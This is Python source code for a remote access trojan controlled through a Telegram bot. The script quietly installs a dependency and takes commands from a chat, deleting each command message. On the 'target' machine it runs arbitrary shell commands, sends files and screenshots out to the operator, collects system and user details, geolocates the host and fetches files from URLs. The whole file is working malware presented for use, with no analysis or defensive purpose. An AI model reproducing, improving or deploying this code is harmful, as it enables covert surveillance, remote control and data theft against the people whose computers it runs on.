import os
import platform
import subprocess
import time
import requests

try:
    from PIL import ImageGrab
except ImportError:
    pkg = "pillow"
    if platform.system().startswith("Windows"):
        os.system(f"python -m pip install {pkg} -q -q -q")
    else:
        os.system(f"python3 -m pip install {pkg} -q -q -q")
    from PIL import ImageGrab

TOKEN = ''   # Set your Telegram bot token here
CHAT_ID = ''  # Set your chat ID here
processed_message_ids = []

# ---------------- Utility Functions ----------------
def send_message(text):
    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
    params = {'chat_id': CHAT_ID, 'text': text}
    if requests.get(url, params=params).status_code != 200:
        print("Failed to send message.")

def send_file(filename):
    url = f"https://api.telegram.org/bot{TOKEN}/sendDocument"
    with open(filename, 'rb') as file:
        files = {'document': file}
        data = {'chat_id': CHAT_ID}
        if requests.post(url, data=data, files=files).status_code != 200:
            print("Failed to send file.")

def delete_message(message_id):
    url = f"https://api.telegram.org/bot{TOKEN}/deleteMessage"
    params = {'chat_id': CHAT_ID, 'message_id': message_id}
    requests.get(url, params=params)

def get_updates(offset=None):
    url = f"https://api.telegram.org/bot{TOKEN}/getUpdates"
    response = requests.get(url, params={'offset': offset, 'timeout': 60})
    if response.status_code == 200:
        return response.json().get('result', [])
    print(f"Failed to get updates. Status code: {response.status_code}")
    return []

# ---------------- Command Execution ----------------
def execute_command(cmd):
    try:
        if cmd == "info":
            return get_system_info()
        elif cmd == "location":
            return get_location()
        elif cmd == "screenshot":
            return capture_screenshot()
        elif cmd.startswith("download "):
            filename = cmd[9:].strip()
            return download_file(filename)
        elif cmd.startswith("get "):
            url = cmd[4:].strip()
            return get_file_from_url(url)
        elif cmd.startswith("cd "):
            return change_directory(cmd[3:].strip())
        elif cmd == "cd ..":
            os.chdir("..")
            return "Changed directory to: " + os.getcwd()
        elif cmd == "help":
            return get_help_text()
        else:
            return run_shell_command(cmd)
    except Exception as e:
        return f"Error executing command: {str(e)}"

def get_system_info():
    info = {
        "Platform": platform.platform(),
        "System": platform.system(),
        "Node Name": platform.node(),
        "Release": platform.release(),
        "Version": platform.version(),
        "Machine": platform.machine(),
        "Processor": platform.processor(),
        "CPU Cores": os.cpu_count(),
        "Username": os.getlogin(),
    }
    return "\n".join(f"{k}: {v}" for k, v in info.items())

def get_location():
    try:
        ip = requests.get("https://ifconfig.me/ip").text.strip()
        data = requests.get(f"http://ip-api.com/json/{ip}").json()
        return f"IP: {ip}\nCountry: {data.get('country')}\nRegion: {data.get('region')}\nCity: {data.get('city')}\nLatitude: {data.get('lat')}\nLongitude: {data.get('lon')}\nTimezone: {data.get('timezone')}\nISP: {data.get('isp')}"
    except:
        return "Failed to fetch location."

def capture_screenshot():
    file_path = "screenshot.png"
    ImageGrab.grab().save(file_path)
    send_file(file_path)
    os.remove(file_path)
    return "Screenshot sent."

def download_file(filename):
    if os.path.isfile(filename):
        send_file(filename)
        return f"File '{filename}' sent."
    return f"File '{filename}' not found."

def get_file_from_url(url):
    try:
        r = requests.get(url)
        if r.status_code == 200:
            fname = url.split("/")[-1]
            with open(fname, "wb") as f:
                f.write(r.content)
            return f"File downloaded as '{fname}'."
        return f"Failed to download file. Status: {r.status_code}"
    except Exception as e:
        return f"Error downloading file: {str(e)}"

def change_directory(path):
    try:
        os.chdir(path)
        return f"Directory changed to: {os.getcwd()}"
    except FileNotFoundError:
        return f"Directory '{path}' not found."

def run_shell_command(cmd):
    try:
        return subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT).decode().strip()
    except subprocess.CalledProcessError as e:
        return f"Command failed: {e.output.decode().strip()}"

def get_help_text():
    return '''
HELP MENU:
CMD Commands        | Execute cmd commands directly in bot
cd ..               | Change to parent directory
cd foldername       | Change to specific folder
download filename   | Download File From Target
screenshot          | Capture Screenshot
info                | Get System Info
location            | Get Target Location
get url             | Download File From URL
'''

# ---------------- Update Handling ----------------
def handle_updates(updates):
    highest_update_id = 0
    for update in updates:
        if "message" in update and "text" in update["message"]:
            msg_id = update["message"]["message_id"]
            if msg_id not in processed_message_ids:
                processed_message_ids.append(msg_id)
                delete_message(msg_id)
                res = execute_command(update["message"]["text"])
                send_message(res)
        highest_update_id = max(highest_update_id, update["update_id"])
    return highest_update_id

# ---------------- Main Loop ----------------
def main():
    offset = None
    while True:
        updates = get_updates(offset)
        if updates:
            offset = handle_updates(updates) + 1
            processed_message_ids.clear()
        else:
            print("No updates found.")
        time.sleep(1)

if __name__ == "__main__":
    main()
